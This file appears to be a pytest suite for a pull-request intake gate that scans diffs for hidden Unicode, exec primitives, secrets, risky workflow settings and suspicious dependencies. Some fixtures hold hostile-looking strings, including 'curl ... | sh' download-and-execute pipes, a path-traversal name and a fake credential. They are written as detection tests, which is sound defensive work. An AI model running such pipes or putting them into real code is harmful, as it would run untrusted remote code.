"""Tests for the PR intake gate. Every fixture is an inert string: nothing is executed or fetched.

By Ailton Rocha (Lyon.) · github.com/lyonzin
"""

from __future__ import annotations

import io
import json
import time
import urllib.error
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any, Callable, Optional, Sequence

import pytest

from scripts import check_pr_intake as cli
from scripts import pr_intake_github as github
from scripts.pr_intake_deps import detect_dependency_changes, edit_distance
from scripts.pr_intake_detectors import (
    detect_blobs,
    detect_content_rules,
    detect_hidden_unicode,
    detect_path_findings,
    detect_secrets,
    scan_unicode,
)
from scripts.pr_intake_manifests import detect_gate_config, detect_test_integrity, detect_workflow_changes
from scripts.pr_intake_model import (
    BLOCK,
    INFO,
    KLASS_CONTENT,
    WARN,
    ChangedFile,
    Finding,
    PullRequest,
    cap_findings,
    iter_diff_lines,
    sanitize_inline,
)
from scripts.pr_intake_oddities import detect_import_time_effects, detect_unreviewable
from scripts.pr_intake_policy import (
    WAIVER_LABEL,
    apply_trust,
    decide,
    detect_pr_hygiene,
    is_bump_only,
    render_report,
    run_detectors,
    waiver_is_valid,
)

NOW = datetime(2026, 12, 19, tzinfo=timezone.utc)


def make_patch(added: Sequence[str] = (), removed: Sequence[str] = (), start: int = 1) -> str:
    """API-shaped patch: one hunk, removed lines first, then added lines."""
    head = "@@ -%d,%d +%d,%d @@" % (start, len(removed), start, len(added))
    return "\n".join([head] + ["-" + line for line in removed] + ["+" + line for line in added])


def changed(
    path: str, added: Sequence[str] = (), removed: Sequence[str] = (), status: str = "modified", **extra: Any
) -> ChangedFile:
    patch = extra.pop("patch", make_patch(added, removed))
    return ChangedFile(path, status, len(added), len(removed), patch, extra.pop("previous_filename", None))


def codes(findings: Sequence[Finding]) -> set[str]:
    return {f.code for f in findings}


def severity_of(findings: Sequence[Finding], code: str) -> Optional[str]:
    return next((f.severity for f in findings if f.code == code), None)


# ---------------------------------------------------------------- model


def test_given_two_hunks_when_iterating_then_new_file_line_numbers_follow_the_hunks() -> None:
    patch = "@@ -1,2 +1,2 @@\n ctx\n-old\n+new\n@@ -10,1 +20,2 @@\n ctx2\n+added"
    assert [(t, n) for t, n, _ in iter_diff_lines(patch)] == [(" ", 1), ("-", 2), ("+", 2), (" ", 20), ("+", 21)]


def test_given_hostile_text_when_sanitized_then_markdown_and_control_characters_are_neutralised() -> None:
    cleaned = sanitize_inline("a`b|c\u202ed\x1b[31m ::set-output")
    assert (
        "`" not in cleaned
        and "|" not in cleaned
        and "\u202e" not in cleaned
        and "<U+202E>" in cleaned
        and "::" not in cleaned
    )


def test_given_long_text_when_sanitized_then_it_is_truncated() -> None:
    assert len(sanitize_inline("x" * 500)) <= 80


def test_given_many_identical_findings_when_capped_then_only_three_survive() -> None:
    many = [Finding("X", WARN, KLASS_CONTENT, "f.py", n, "m") for n in range(10)]
    assert len(cap_findings(many)) == 3


# ---------------------------------------------------------------- paths


@pytest.mark.parametrize(
    "path,code",
    [
        (".claude/settings.json", "AGENT_FILE"),
        ("docs/CLAUDE.md", "AGENT_FILE"),
        (".mcp.json", "AGENT_FILE"),
        (".github/workflows/ci.yml", "WORKFLOW_FILE"),
        (".github/CODEOWNERS", "GATE_FILE"),
        ("scripts/check_changelog.py", "GATE_FILE"),
        (".github/test-count-baseline.txt", "GATE_FILE"),
        ("setup.py", "AUTOEXEC_FILE"),
        ("pkg/evil.pth", "AUTOEXEC_FILE"),
        (".pre-commit-config.yaml", "AUTOEXEC_FILE"),
        (".vscode/tasks.json", "IDE_FILE"),
        (".npmrc", "ENV_REDIRECT"),
        ("lib/native.so", "BINARY_FILE"),
        ("model.pkl", "PICKLE_FILE"),
        ("tests/conftest.py", "TEST_HOOK_FILE"),
    ],
)
def test_given_a_sensitive_path_when_scanned_then_the_rule_code_is_reported(path: str, code: str) -> None:
    assert code in codes(detect_path_findings([changed(path, ["x"])]))


def test_given_a_plain_doc_when_scanned_then_nothing_is_reported() -> None:
    assert detect_path_findings([changed("docs/notes.md", ["hello"])]) == []


def test_given_a_rename_from_a_gate_file_when_scanned_then_the_old_name_is_caught() -> None:
    renamed = changed("tools/moved.py", ["x"], status="renamed", previous_filename="scripts/check_test_count.py")
    assert "GATE_FILE" in codes(detect_path_findings([renamed]))


def test_given_a_traversal_path_when_scanned_then_it_blocks() -> None:
    assert severity_of(detect_path_findings([changed("a/../../etc/x", ["x"])]), "PATH_ODD") == BLOCK


def test_given_an_image_when_scanned_then_it_is_informational() -> None:
    assert (
        severity_of(detect_path_findings([changed("docs/shot.png", status="added", patch=None)]), "IMAGE_FILE") == INFO
    )


# ---------------------------------------------------------------- unicode


def test_given_bidi_control_in_python_when_scanned_then_it_blocks() -> None:
    found = detect_hidden_unicode([changed("a.py", ["x = 'a\u202eb'"])])
    assert severity_of(found, "UNICODE_BIDI") == BLOCK


def test_given_zero_width_space_when_in_code_then_block_and_when_in_docs_then_warn() -> None:
    code = detect_hidden_unicode([changed("a.py", ["x\u200b = 1"])])
    docs = detect_hidden_unicode([changed("a.md", ["x\u200b = 1"])])
    assert (severity_of(code, "UNICODE_INVISIBLE"), severity_of(docs, "UNICODE_INVISIBLE")) == (BLOCK, WARN)


def test_given_tag_characters_in_markdown_when_scanned_then_they_block() -> None:
    assert severity_of(detect_hidden_unicode([changed("a.md", ["hi \U000e0049\U000e0047"])]), "UNICODE_TAG") == BLOCK


def test_given_emoji_join_and_presentation_selector_when_scanned_then_they_are_allowed() -> None:
    assert scan_unicode("dev \U0001f468\u200d\U0001f4bb \u2705\ufe0f ok", in_code=False) == []


def test_given_bom_at_file_start_when_scanned_then_it_is_allowed() -> None:
    assert scan_unicode("\ufeffimport os", in_code=True, is_file_start=True) == []


def test_given_cyrillic_a_inside_a_latin_word_when_scanned_then_confusable_blocks() -> None:
    assert severity_of(detect_hidden_unicode([changed("a.py", ["p\u0430ssword = 1"])]), "UNICODE_CONFUSABLE") == BLOCK


def test_given_portuguese_and_pure_cyrillic_text_when_scanned_then_nothing_is_reported() -> None:
    assert scan_unicode("configura\u00e7\u00e3o \u043f\u0440\u0438\u0432\u0435\u0442", in_code=True) == []


# ---------------------------------------------------------------- content


@pytest.mark.parametrize(
    "line",
    [
        "eval(data)",
        "exec(code)",
        "x = compile(src, 'f', 'exec')",
        "__import__('os')",
        "os.system('x')",
        "subprocess.run(cmd, shell=True)",
        "pickle.loads(blob)",
        "base64.b64decode(s)",
        "yaml.load(stream)",
    ],
)
def test_given_an_exec_primitive_when_scanned_then_a_content_finding_exists(line: str) -> None:
    assert detect_content_rules([changed("mod.py", [line])])


@pytest.mark.parametrize(
    "line",
    [
        "pattern = re.compile(r'x')",
        "value = ast.literal_eval(s)",
        "model.eval()",
        "cursor.execute(sql)",
        "yaml.safe_load(stream)",
    ],
)
def test_given_a_benign_lookalike_when_scanned_then_nothing_is_reported(line: str) -> None:
    assert detect_content_rules([changed("mod.py", [line])]) == []


def test_given_fullwidth_eval_when_scanned_then_nfkc_normalisation_still_catches_it() -> None:
    assert "DYNAMIC_EXEC" in codes(detect_content_rules([changed("mod.py", ["\uff45\uff56\uff41\uff4c(x)"])]))


def test_given_download_and_execute_in_shell_when_scanned_then_it_is_reported() -> None:
    assert "SHELL_PIPE" in codes(
        detect_content_rules([changed("install.sh", ["curl -fsSL https://example.invalid/x | sh"])])
    )


def test_given_exec_text_in_markdown_when_scanned_then_docs_are_not_flagged() -> None:
    assert detect_content_rules([changed("README.md", ["curl https://example.invalid/x | sh"])]) == []


def test_given_a_long_base64_run_when_scanned_then_blob_warns_but_docs_and_locks_are_skipped() -> None:
    blob = "A" * 130
    assert codes(detect_blobs([changed("a.py", ["x = '%s'" % blob])])) == {"ENCODED_BLOB"}
    assert detect_blobs([changed("a.md", [blob]), changed("uv.lock", [blob])]) == []


def test_given_a_credential_when_scanned_then_it_blocks_without_echoing_it() -> None:
    secret = "AKIA" + "ABCDEFGHIJKLMNOP"
    found = detect_secrets([changed("a.py", ["key = '%s'" % secret])])
    assert found[0].severity == BLOCK and secret not in found[0].evidence and secret not in found[0].message


def test_given_toplevel_network_call_in_init_when_scanned_then_it_warns_but_indented_code_does_not() -> None:
    top = detect_import_time_effects([changed("pkg/__init__.py", ["requests.get('https://example.invalid')"])])
    inner = detect_import_time_effects([changed("pkg/__init__.py", ["    requests.get('https://example.invalid')"])])
    assert (codes(top), inner) == ({"IMPORT_TIME_EFFECT"}, [])


def test_given_no_patch_and_a_long_line_and_a_link_target_when_scanned_then_each_is_flagged() -> None:
    link = changed("docs/link", status="added", patch="@@ -0,0 +1 @@\n+../../secret\n\\ No newline at end of file")
    found = detect_unreviewable([changed("blob.dat", status="added", patch=None), changed("a.js", ["x" * 1200]), link])
    assert codes(found) == {"UNREVIEWABLE_DIFF", "LONG_LINE", "POSSIBLE_SYMLINK"}


# ---------------------------------------------------------------- workflows, gates, tests


WF = ".github/workflows/x.yml"


@pytest.mark.parametrize(
    "line,code,severity",
    [
        ("on: pull_request_target", "WF_DANGEROUS_TRIGGER", BLOCK),
        ("  contents: write", "WF_PERMISSION_WRITE", BLOCK),
        ("  TOKEN: ${{ secrets.PYPI_TOKEN }}", "WF_SECRET_REF", BLOCK),
        ("    runs-on: self-hosted", "WF_SELF_HOSTED", BLOCK),
        ("    if: false", "WF_GATE_DISABLED", BLOCK),
        ("    continue-on-error: true", "WF_GATE_SOFTENED", WARN),
        ("      - uses: someone/action@v1", "WF_ACTION_UNPINNED", WARN),
        ("      - uses: actions/checkout@v7", "WF_ACTION_TAG", INFO),
        ("      - uses: someone/action@" + "a" * 40, "WF_ACTION_PINNED", INFO),
        ("        run: echo ${{ github.event.pull_request.title }}", "WF_INJECTION_SINK", WARN),
    ],
)
def test_given_a_workflow_line_when_scanned_then_code_and_severity_match(line: str, code: str, severity: str) -> None:
    assert severity_of(detect_workflow_changes([changed(WF, [line])]), code) == severity


def test_given_an_env_mapping_with_an_event_expression_when_scanned_then_it_is_not_a_sink() -> None:
    assert "WF_INJECTION_SINK" not in codes(
        detect_workflow_changes([changed(WF, ["          TITLE: ${{ github.event.pull_request.title }}"])])
    )


def test_given_a_lowered_coverage_floor_when_scanned_then_it_blocks() -> None:
    found = detect_gate_config([changed("pyproject.toml", ["fail_under = 60"], ["fail_under = 80"])])
    assert severity_of(found, "COVERAGE_FLOOR_LOWERED") == BLOCK


def test_given_changed_addopts_when_scanned_then_it_warns() -> None:
    assert (
        severity_of(detect_gate_config([changed("pyproject.toml", ["addopts = '-k not slow'"])]), "GATE_CONFIG_CHANGED")
        == WARN
    )


def test_given_tests_deleted_when_scanned_then_net_deletion_warns() -> None:
    gone = changed("tests/test_a.py", [], ["def test_one():", "def test_two():", "def test_three():"])
    assert "TEST_NET_DELETION" in codes(detect_test_integrity([gone]))


def test_given_a_new_skip_when_scanned_then_it_warns_and_skipif_is_only_info() -> None:
    found = detect_test_integrity(
        [changed("tests/test_a.py", ["@pytest.mark.skip(reason='x')", "@pytest.mark.skipif(win)"])]
    )
    assert (severity_of(found, "TEST_BYPASS"), severity_of(found, "TEST_SKIPIF")) == (WARN, INFO)


# ---------------------------------------------------------------- dependencies


def test_given_a_new_requirement_when_scanned_then_new_dependency_warns_and_a_bump_is_info() -> None:
    new = detect_dependency_changes([changed("requirements.txt", ["somelib>=1.0"])])
    bump = detect_dependency_changes([changed("requirements.txt", ["requests>=2.40"], ["requests>=2.33"])])
    assert (severity_of(new, "NEW_DEPENDENCY"), severity_of(bump, "DEP_VERSION_CHANGE")) == (WARN, INFO)


@pytest.mark.parametrize(
    "path,line",
    [
        ("requirements.txt", "pkg @ https://example.invalid/pkg.whl"),
        ("requirements.txt", "--extra-index-url https://example.invalid/simple"),
        ("requirements.txt", "git+https://example.invalid/x.git#egg=x"),
        ("pyproject.toml", '    "pkg @ https://example.invalid/p.whl",'),
        ("pyproject.toml", 'extra-index-url = "https://example.invalid/simple"'),
    ],
)
def test_given_a_dependency_source_override_when_scanned_then_it_blocks(path: str, line: str) -> None:
    assert severity_of(detect_dependency_changes([changed(path, [line])]), "DEP_SOURCE_OVERRIDE") == BLOCK


def test_given_a_name_close_to_a_popular_package_when_scanned_then_typosquat_warns() -> None:
    assert "DEP_TYPOSQUAT" in codes(detect_dependency_changes([changed("requirements.txt", ["reqeusts>=2.0"])]))


def test_given_swapped_inserted_and_equal_names_when_measuring_then_distances_are_one_one_zero() -> None:
    assert (
        edit_distance("reqeusts", "requests"),
        edit_distance("requestss", "requests"),
        edit_distance("numpy", "numpy"),
    ) == (1, 1, 0)


def test_given_keyword_strings_in_pyproject_when_scanned_then_they_are_not_dependencies() -> None:
    assert detect_dependency_changes([changed("pyproject.toml", ['    "rag",', '    "mcp-server",'])]) == []


def test_given_unquoted_toml_keys_in_pyproject_when_scanned_then_they_are_not_dependencies() -> None:
    lines = ["pytest_add_cli_args_test_selection = [", "warn_unreachable = true", "max_line = 120"]
    assert detect_dependency_changes([changed("pyproject.toml", lines)]) == []


def test_given_a_quoted_requirement_in_pyproject_when_scanned_then_it_is_a_new_dependency() -> None:
    assert "NEW_DEPENDENCY" in codes(detect_dependency_changes([changed("pyproject.toml", ['    "somelib>=1.0",'])]))


def test_given_a_console_script_or_build_backend_change_when_scanned_then_it_blocks() -> None:
    entry = detect_dependency_changes([changed("pyproject.toml", ['evil = "pkg.mod:main"'])])
    backend = detect_dependency_changes([changed("pyproject.toml", ['build-backend = "other.backend"'])])
    assert (codes(entry), codes(backend)) == ({"BUILD_HOOK_OR_ENTRYPOINT"}, {"BUILD_HOOK_OR_ENTRYPOINT"})


def test_given_npm_lifecycle_script_and_new_dependency_when_scanned_then_block_and_warn() -> None:
    found = detect_dependency_changes(
        [changed("npm/package.json", ['"postinstall": "node x.js"', '"leftpadder": "^1.0.0"', '"version": "5.3.0"'])]
    )
    assert (severity_of(found, "NPM_LIFECYCLE_SCRIPT"), severity_of(found, "NEW_DEPENDENCY"), len(found)) == (
        BLOCK,
        WARN,
        2,
    )


def test_given_a_dockerfile_edit_when_scanned_then_base_image_and_remote_add_warn() -> None:
    found = detect_dependency_changes(
        [changed("Dockerfile", ["FROM python:3.14-slim", "ADD https://example.invalid/x /x"])]
    )
    assert codes(found) == {"BASE_IMAGE_CHANGED", "DOCKER_ADD_URL"}


# ---------------------------------------------------------------- policy


def pr(**overrides: Any) -> PullRequest:
    base = dict(
        title="fix(search): handle empty query",
        body="Fixes #12 with a regression test for the empty query case.",
        author="alice",
        association="CONTRIBUTOR",
        is_fork=True,
        additions=10,
        deletions=2,
        changed_files=2,
    )
    base.update(overrides)
    return PullRequest(**base)  # type: ignore[arg-type]


def test_given_a_clean_pr_when_checked_for_hygiene_then_nothing_above_info_is_reported() -> None:
    assert [f for f in detect_pr_hygiene(pr(), [changed("mcp_server/a.py", ["x = 1"])]) if f.severity != INFO] == []


def test_given_weak_metadata_when_checked_then_title_body_and_chore_mismatch_warn() -> None:
    weak = detect_pr_hygiene(pr(title="update stuff", body=""), [])
    mismatch = detect_pr_hygiene(pr(title="chore: tidy"), [changed("mcp_server/a.py", ["x = 1"])])
    assert {"TITLE_FORMAT", "BODY_TOO_SHORT"} <= codes(weak) and "TITLE_TYPE_MISMATCH" in codes(mismatch)


def test_given_new_account_and_first_time_author_when_checked_then_both_are_flagged() -> None:
    found = detect_pr_hygiene(pr(association="FIRST_TIME_CONTRIBUTOR", author_age_days=3), [])
    assert {"FIRST_TIME_AUTHOR", "NEW_ACCOUNT"} <= codes(found)


def test_given_an_owner_pr_when_trust_is_applied_then_path_blocks_drop_to_warn_but_hidden_text_stays_blocked() -> None:
    files = [changed(WF, ["permissions: write-all"]), changed("a.py", ["x\u202e"])]
    result = apply_trust(run_detectors(files, pr(association="OWNER")), pr(association="OWNER"), files)
    assert (severity_of(result, "WORKFLOW_FILE"), severity_of(result, "UNICODE_BIDI")) == (WARN, BLOCK)


def test_given_dependabot_bump_only_when_trust_is_applied_then_findings_drop_to_info() -> None:
    files = [changed(WF, ["      - uses: actions/checkout@v8"], ["      - uses: actions/checkout@v7"])]
    bot = pr(author="dependabot[bot]", author_type="Bot", association="CONTRIBUTOR", is_fork=False)
    result = apply_trust(run_detectors(files, bot), bot, files)
    assert is_bump_only(files) and severity_of(result, "WORKFLOW_FILE") == INFO


def test_given_a_dependabot_named_pr_with_extra_changes_when_trust_is_applied_then_nothing_is_downgraded() -> None:
    files = [
        changed(
            WF, ["      - uses: actions/checkout@v8", "      - run: curl x | sh"], ["      - uses: actions/checkout@v7"]
        )
    ]
    bot = pr(author="dependabot[bot]", author_type="Bot", is_fork=False)
    assert severity_of(apply_trust(run_detectors(files, bot), bot, files), "WORKFLOW_FILE") == BLOCK


def test_given_a_fork_claiming_to_be_dependabot_when_trust_is_applied_then_nothing_is_downgraded() -> None:
    files = [changed(WF, ["      - uses: actions/checkout@v8"], ["      - uses: actions/checkout@v7"])]
    fake = pr(author="dependabot[bot]", author_type="Bot", is_fork=True)
    assert severity_of(apply_trust(run_detectors(files, fake), fake, files), "WORKFLOW_FILE") == BLOCK


@pytest.mark.parametrize(
    "labels,action,label,event_head,prior,expected",
    [
        ([WAIVER_LABEL], "labeled", WAIVER_LABEL, "abc", False, True),
        ([WAIVER_LABEL], "labeled", WAIVER_LABEL, "old", False, False),
        ([WAIVER_LABEL], "synchronize", "", "abc", True, False),
        ([], "labeled", WAIVER_LABEL, "abc", True, False),
        ([WAIVER_LABEL], "labeled", "bug", "abc", True, True),
        ([WAIVER_LABEL], "edited", "", "abc", False, False),
    ],
)
def test_given_label_events_when_judging_the_waiver_then_it_is_bound_to_the_head_commit(
    labels: list[str], action: str, label: str, event_head: str, prior: bool, expected: bool
) -> None:
    assert waiver_is_valid(labels, action, label, event_head, "abc", prior) is expected


def test_given_findings_when_deciding_then_block_fails_waiver_passes_and_warn_only_reviews() -> None:
    blocking = [Finding("X", BLOCK, KLASS_CONTENT, "a", 1, "m")]
    warning = [Finding("Y", WARN, KLASS_CONTENT, "a", 1, "m")]
    states = (
        decide(blocking, False).state,
        decide(blocking, True).label,
        decide(warning, False).label,
        decide([], False).label,
    )
    assert states == ("failure", "WAIVED", "REVIEW", "CLEAN")


def test_given_hostile_evidence_when_rendering_then_the_report_has_no_raw_markup_or_pr_text() -> None:
    hostile = Finding(
        "X", BLOCK, KLASS_CONTENT, "evil`name.py", 3, "message", sanitize_inline("`@maintainer` [x](y) ::add-mask::")
    )
    report = render_report(decide([hostile], False), [hostile], "abcdef1234")
    assert report.startswith("<!-- pr-intake:v1 -->") and "::add-mask::" not in report and "evil`name" not in report


# ---------------------------------------------------------------- GitHub/PyPI client with a fake opener


class FakeResponse(io.BytesIO):
    def __enter__(self) -> "FakeResponse":
        return self

    def __exit__(self, *exc: object) -> None:
        self.close()


def fake_opener(routes: dict[str, Any]):  # type: ignore[no-untyped-def]
    def opener(request: Any, timeout: int = 0) -> FakeResponse:
        url = request.full_url
        for suffix, payload in routes.items():
            if url.endswith(suffix) or suffix in url:
                return FakeResponse(json.dumps(payload).encode())
        raise urllib.error.HTTPError(url, 404, "not found", {}, None)  # type: ignore[arg-type]

    return opener


def test_given_an_owner_pr_when_trust_is_applied_then_housekeeping_is_info_and_hidden_text_still_blocks() -> None:
    files = [
        changed("pyproject.toml", ["# note"]),
        changed("tests/conftest.py", ["x = 1"]),
        changed("a.py", ["x\u202e"]),
    ]
    owner = pr(association="OWNER", title="update stuff", body="")
    result = apply_trust(run_detectors(files, owner), owner, files)
    assert (
        severity_of(result, "PACKAGING_FILE"),
        severity_of(result, "TEST_HOOK_FILE"),
        severity_of(result, "TITLE_FORMAT"),
        severity_of(result, "UNICODE_BIDI"),
    ) == (INFO, INFO, INFO, BLOCK)


def test_given_a_lockfile_when_scanned_then_it_warns_even_without_a_patch() -> None:
    lock = changed("uv.lock", status="added", patch=None)
    assert severity_of(detect_path_findings([lock]), "LOCKFILE") == WARN


def test_given_runtime_skips_when_scanned_then_they_are_info_and_unconditional_skips_warn() -> None:
    found = detect_test_integrity([changed("tests/test_a.py", ["    pytest.skip('no gpu')", "@pytest.mark.xfail"])])
    assert (severity_of(found, "TEST_SKIPIF"), severity_of(found, "TEST_BYPASS")) == (INFO, WARN)


def test_given_a_long_prose_line_when_scanned_then_docs_are_not_flagged_but_code_is() -> None:
    long_line = "word " * 300
    assert detect_unreviewable([changed("docs/a.md", [long_line])]) == []
    assert "LONG_LINE" in codes(detect_unreviewable([changed("a.js", [long_line])]))


def test_given_info_findings_when_rendering_then_the_comment_hides_them_and_the_summary_lists_them() -> None:
    info = Finding("NO_LINKED_ISSUE", INFO, "hygiene", "", 0, "no issue reference")
    warn = Finding("X", WARN, KLASS_CONTENT, "a.py", 2, "m")
    verdict = decide([info, warn], False)
    comment = render_report(verdict, [info, warn], "abcdef1234")
    summary = render_report(verdict, [info, warn], "abcdef1234", include_info=True)
    assert ("NO_LINKED_ISSUE" in comment, "NO_LINKED_ISSUE" in summary, "`X`" in comment) == (False, True, True)


def test_given_a_foreign_host_when_fetching_then_the_client_refuses_before_sending_the_token() -> None:
    with pytest.raises(cli.IntakeError):
        cli.http_get_json("https://evil.example/x", "token", fake_opener({}))


def test_given_two_pages_of_files_when_fetching_then_all_files_are_returned() -> None:
    page1 = [
        {"filename": "f%d.py" % n, "status": "added", "additions": 1, "deletions": 0, "patch": "@@ -0,0 +1 @@\n+x"}
        for n in range(100)
    ]
    page2 = [{"filename": "last.py", "status": "added", "additions": 1, "deletions": 0}]
    opener = fake_opener({"&page=1": page1, "&page=2": page2})
    assert len(cli.fetch_changed_files("o/r", 1, "t", opener)) == 101


def test_given_pypi_404_and_fresh_release_when_enriching_then_block_and_warn() -> None:
    new = [
        Finding("NEW_DEPENDENCY", WARN, "dependency", "requirements.txt", 1, "m", "ghostpkg"),
        Finding("NEW_DEPENDENCY", WARN, "dependency", "requirements.txt", 2, "m", "freshpkg"),
    ]
    fresh = {
        "info": {"license": "MIT"},
        "releases": {"1.0": [{"upload_time_iso_8601": (NOW - timedelta(days=2)).isoformat()}]},
    }
    found = cli.enrich_new_dependencies(new, NOW, fake_opener({"/freshpkg/json": fresh}))
    assert {"DEP_NOT_ON_PYPI", "DEP_NEW_PACKAGE", "DEP_FRESH_RELEASE"} <= codes(found)


def test_given_npm_dependencies_when_enriching_then_pypi_is_not_queried() -> None:
    npm = [Finding("NEW_DEPENDENCY", WARN, "dependency", "npm/package.json", 1, "m", "leftpadder")]
    assert cli.enrich_new_dependencies(npm, NOW, fake_opener({})) == []


def test_given_statuses_when_checking_prior_waiver_then_only_the_workflow_bot_counts() -> None:
    forged = [{"context": "PR Intake", "description": "waived x", "creator": {"login": "someone"}}]
    genuine = [
        {"context": "PR Intake", "description": "waived for this commit", "creator": {"login": "github-actions[bot]"}}
    ]
    assert (
        cli.has_prior_waiver("o/r", "abc", "t", fake_opener({"/statuses": forged})),
        cli.has_prior_waiver("o/r", "abc", "t", fake_opener({"/statuses": genuine})),
    ) == (False, True)


def pull_payload(head: str = "a" * 40, labels: Optional[list[dict[str, str]]] = None) -> dict[str, Any]:
    return {
        "title": "fix(a): thing",
        "body": "Fixes #1 with enough description to pass hygiene.",
        "user": {"login": "alice", "type": "User"},
        "author_association": "CONTRIBUTOR",
        "head": {"sha": head, "repo": {"full_name": "alice/r"}},
        "base": {"repo": {"full_name": "o/r"}},
        "additions": 1,
        "deletions": 0,
        "changed_files": 1,
        "labels": labels or [],
    }


def run_main(tmp_path: Any, files: list[dict[str, Any]]) -> tuple[int, str]:
    out = tmp_path / "out.txt"
    env = {"GITHUB_OUTPUT": str(out), "RUNNER_TEMP": str(tmp_path), "GITHUB_REPOSITORY": "o/r", "GH_TOKEN": "t"}
    routes = {
        "/files": files,
        "/users/alice": {"created_at": "2020-01-01T00:00:00Z"},
        "/statuses": [],
        "/pulls/7": pull_payload(),
    }
    code = cli.main(["--pr", "7"], env, fake_opener(routes))
    return code, out.read_text()


def test_given_a_hidden_unicode_diff_when_running_main_then_exit_is_one_and_status_is_failure(tmp_path: Any) -> None:
    code, output = run_main(
        tmp_path,
        [
            {
                "filename": "a.py",
                "status": "added",
                "additions": 1,
                "deletions": 0,
                "patch": "@@ -0,0 +1 @@\n+x = 'a\u202eb'",
            }
        ],
    )
    assert code == 1 and "state=failure" in output


def test_given_a_clean_diff_when_running_main_then_exit_is_zero_and_status_is_success(tmp_path: Any) -> None:
    code, output = run_main(
        tmp_path,
        [
            {
                "filename": "docs/a.md",
                "status": "modified",
                "additions": 1,
                "deletions": 0,
                "patch": "@@ -1 +1 @@\n+hello",
            }
        ],
    )
    assert code == 0 and "state=success" in output


# ---------------------------------------------------------------- security review regressions (19/12/2026)

WORKFLOWS = Path(__file__).resolve().parents[1] / ".github" / "workflows"


def elapsed(action: Callable[[], object]) -> float:
    start = time.perf_counter()
    action()
    return time.perf_counter() - start


def test_given_bidi_past_the_line_cap_when_scanned_then_bidi_and_truncation_block() -> None:
    found = run_detectors([changed("a.py", ["# " + "a" * 4500 + "\u202eevil"], status="added")], pr())
    assert (severity_of(found, "UNICODE_BIDI"), severity_of(found, "DIFF_TRUNCATED")) == (BLOCK, BLOCK)


def test_given_a_patch_past_the_patch_cap_when_scanned_then_bidi_and_truncation_block() -> None:
    padding = ["x = 1  # " + "a" * 1900] * 600
    found = run_detectors([changed("a.py", padding + ["eval(x)  # \u202e"], status="added")], pr())
    assert (severity_of(found, "UNICODE_BIDI"), severity_of(found, "DIFF_TRUNCATED")) == (BLOCK, BLOCK)


def test_given_a_text_file_without_patch_when_scanned_then_unreviewable_blocks() -> None:
    found = detect_unreviewable([changed("a.py", status="modified", patch=None)])
    assert severity_of(found, "UNREVIEWABLE_DIFF") == BLOCK


def test_given_an_image_without_patch_when_scanned_then_it_is_not_unreviewable() -> None:
    assert "UNREVIEWABLE_DIFF" not in codes(detect_unreviewable([changed("a.png", status="added", patch=None)]))


def test_given_injection_sink_bait_lines_when_scanning_a_workflow_then_it_finishes_under_a_second() -> None:
    files = [changed(".github/workflows/x.yml", ["${{ github.event.issue.x " * 160] * 250)]
    assert elapsed(lambda: detect_workflow_changes(files)) < 1.0


def test_given_many_newlines_in_the_body_when_checking_hygiene_then_it_finishes_under_a_second() -> None:
    assert elapsed(lambda: detect_pr_hygiene(pr(body="\n" * 65000 + "x"), [])) < 1.0


def test_given_shell_pipe_and_shell_true_bait_when_scanning_then_it_finishes_under_a_second() -> None:
    files = [changed("a.py", ["curl subprocess.run(" * 200] * 300)]
    assert elapsed(lambda: detect_content_rules(files)) < 1.0


def test_given_docs_codeowners_when_scanned_then_it_is_a_blocking_gate_file() -> None:
    assert severity_of(detect_path_findings([changed("docs/CODEOWNERS", ["* @x"])]), "GATE_FILE") == BLOCK


def test_given_a_redirect_when_fetching_then_the_client_refuses_to_follow_it() -> None:
    request = urllib.request.Request(github.API_ROOT + "/x", headers={"Authorization": "Bearer t"})
    redirect = github.NoRedirectHandler().redirect_request(request, None, 302, "Found", {}, "https://evil.example/")
    assert redirect is None


def run_label_event(tmp_path: Any, permission: Any) -> str:
    event = {
        "action": "labeled",
        "label": {"name": WAIVER_LABEL},
        "pull_request": {"number": 7, "head": {"sha": "a" * 40}},
        "sender": {"login": "labeler"},
    }
    (tmp_path / "event.json").write_text(json.dumps(event), encoding="utf-8")
    out = tmp_path / "out.txt"
    env = {
        "GITHUB_OUTPUT": str(out),
        "GITHUB_EVENT_PATH": str(tmp_path / "event.json"),
        "GITHUB_REPOSITORY": "o/r",
        "GH_TOKEN": "t",
    }
    routes: dict[str, Any] = {
        "/files": [{"filename": "a.py", "status": "added", "patch": "@@ -0,0 +1 @@\n+x = 'a\u202eb'"}],
        "/users/alice": {"created_at": "2020-01-01T00:00:00Z"},
        "/statuses": [],
        "/pulls/7": pull_payload(labels=[{"name": WAIVER_LABEL}]),
    }
    if permission is not None:
        routes["/collaborators/labeler/permission"] = permission
    cli.main([], env, fake_opener(routes))
    return out.read_text()


def test_given_a_triage_user_applies_the_waiver_when_running_then_the_status_stays_failure(tmp_path: Any) -> None:
    assert "state=failure" in run_label_event(tmp_path, {"permission": "read", "role_name": "triage"})


def test_given_the_permission_api_fails_when_the_waiver_is_applied_then_the_status_stays_failure(
    tmp_path: Any,
) -> None:
    assert "state=failure" in run_label_event(tmp_path, None)


def test_given_a_writer_applies_the_waiver_when_running_then_the_status_is_success(tmp_path: Any) -> None:
    assert "state=success" in run_label_event(tmp_path, {"permission": "write", "role_name": "write"})


def test_given_both_workflows_when_reading_sparse_checkout_then_scripts_init_is_fetched() -> None:
    texts = [(WORKFLOWS / name).read_text(encoding="utf-8") for name in ("pr-intake.yml", "issue-intake.yml")]
    assert all("/scripts/__init__.py" in text for text in texts)


def test_given_the_pr_workflow_when_reading_concurrency_then_label_events_have_an_uncancelled_group() -> None:
    text = (WORKFLOWS / "pr-intake.yml").read_text(encoding="utf-8")
    assert "pr-intake-label-" in text and "cancel-in-progress: ${{" in text


def test_given_the_pr_workflow_when_reading_the_analysis_step_then_it_times_out_before_the_job() -> None:
    text = (WORKFLOWS / "pr-intake.yml").read_text(encoding="utf-8")
    assert "run: python3 -E -s -B -m scripts.check_pr_intake" in text.split("timeout-minutes: 3", 1)[1]


def test_given_the_pr_workflow_when_the_analysis_left_no_state_then_the_sticky_comment_is_replaced() -> None:
    text = (WORKFLOWS / "pr-intake.yml").read_text(encoding="utf-8")
    assert "steps.intake.outputs.state == ''" in text
